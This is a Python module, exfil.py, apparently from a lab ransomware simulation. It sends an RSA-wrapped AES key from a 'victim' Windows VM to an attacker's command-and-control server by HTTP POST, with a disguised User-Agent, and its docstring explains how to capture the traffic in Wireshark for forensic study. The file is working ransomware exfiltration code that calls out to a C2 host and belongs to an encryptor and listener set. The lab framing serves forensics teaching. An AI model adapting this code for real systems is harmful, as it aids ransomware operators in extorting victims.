"""
exfil.py - Runs on Windows 10 VICTIM VM (imported by encryptor.py).

Sends the RSA-wrapped AES key to the attacker's Flask C2 server
over plain HTTP so Wireshark can capture it in transit.

FORENSIC WINDOW (Wireshark):
  - Filter: http.request.method == "POST"
  - Or:     tcp.port == 4444
  - The wrapped key is sent as hex in the POST body
  - If you have the RSA private key, you can decrypt it to recover the AES key
"""

import urllib.request
import urllib.error

# ─── CONFIGURATION ────────────────────────────────────────────────────────────

# IP of your Kali attacker machine on the lab network
C2_IP   = "192.168.1.100"   # <-- change to your Kali IP
C2_PORT = 4444
C2_URL  = f"http://{C2_IP}:{C2_PORT}/receive"

# ──────────────────────────────────────────────────────────────────────────────


def send_key(wrapped_key: bytes):
    """
    HTTP POST the RSA-wrapped AES key to the C2 listener.
    Sent as hex string in the request body for easy Wireshark inspection.
    """
    print(f"[*] Sending wrapped key to C2: {C2_URL}")

    payload = wrapped_key.hex().encode("utf-8")

    req = urllib.request.Request(
        url=C2_URL,
        data=payload,
        method="POST",
        headers={
            "Content-Type": "text/plain",
            "User-Agent":   "Mozilla/5.0",   # blend in slightly
            "X-Session-ID": "lab-sim-001",   # easy to filter in Wireshark
        }
    )

    try:
        with urllib.request.urlopen(req, timeout=10) as response:
            body = response.read().decode("utf-8")
            print(f"[+] C2 acknowledged: {body}")
    except urllib.error.URLError as e:
        print(f"[-] Could not reach C2 server: {e.reason}")
        print(f"    Make sure listener.py is running on Kali at {C2_URL}")
